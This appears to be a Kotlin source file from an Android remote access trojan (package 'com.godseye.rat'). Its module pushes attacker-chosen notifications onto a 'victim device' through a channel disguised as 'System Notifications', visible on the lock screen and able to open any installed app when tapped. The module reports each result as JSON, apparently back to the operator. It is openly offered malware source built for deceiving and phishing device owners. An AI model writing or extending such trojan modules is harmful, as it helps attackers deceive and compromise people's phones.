package com.godseye.rat

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.content.Context
import android.content.Intent
import android.os.Build
import org.json.JSONObject

/**
 * Push arbitrary notifications on the victim device.
 * Channel is created lazily. Icon uses a system drawable so no
 * custom resource is needed in the template APK.
 */
object NotifSender {

    private const val CHANNEL_ID    = "ge_notif"
    private const val CHANNEL_NAME  = "System Notifications"
    private var notifId             = 1000

    fun send(
        ctx: Context,
        title: String,
        body: String,
        ticker: String = "",
        packageToOpen: String = "",   // tap action — opens an app
        bigText: Boolean = false
    ): String {
        return try {
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE)
                     as NotificationManager

            // Create channel (API 26+)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                val ch = NotificationChannel(CHANNEL_ID, CHANNEL_NAME,
                    NotificationManager.IMPORTANCE_HIGH).apply {
                    lockscreenVisibility = Notification.VISIBILITY_PUBLIC
                    enableVibration(true)
                    enableLights(true)
                }
                nm.createNotificationChannel(ch)
            }

            // Tap intent
            val tapIntent: PendingIntent? = if (packageToOpen.isNotBlank()) {
                val launchIntent = ctx.packageManager
                    .getLaunchIntentForPackage(packageToOpen)
                if (launchIntent != null) {
                    launchIntent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    PendingIntent.getActivity(ctx, notifId,
                        launchIntent,
                        PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE)
                } else null
            } else null

            // Build notification
            val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                Notification.Builder(ctx, CHANNEL_ID)
            } else {
                @Suppress("DEPRECATION")
                Notification.Builder(ctx)
            }

            builder.apply {
                setSmallIcon(android.R.drawable.ic_dialog_info)
                setContentTitle(title)
                setContentText(body)
                setAutoCancel(true)
                setWhen(System.currentTimeMillis())
                if (ticker.isNotBlank()) setTicker(ticker)
                if (tapIntent != null) setContentIntent(tapIntent)
                if (bigText) {
                    style = Notification.BigTextStyle().bigText(body)
                }
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                    setVisibility(Notification.VISIBILITY_PUBLIC)
                }
            }

            nm.notify(notifId++, builder.build())

            JSONObject()
                .put("type",  "notif_sent")
                .put("title", title)
                .put("body",  body)
                .put("id",    notifId - 1)
                .toString()

        } catch (t: Throwable) {
            JSONObject().put("type", "notif_sent").put("error", t.message ?: "fail").toString()
        }
    }

    // Cancel all our notifications
    fun cancelAll(ctx: Context): String {
        return try {
            val nm = ctx.getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.cancelAll()
            JSONObject().put("type", "notif_cancel").put("status", "ok").toString()
        } catch (t: Throwable) {
            JSONObject().put("type", "notif_cancel").put("error", t.message ?: "fail").toString()
        }
    }
}
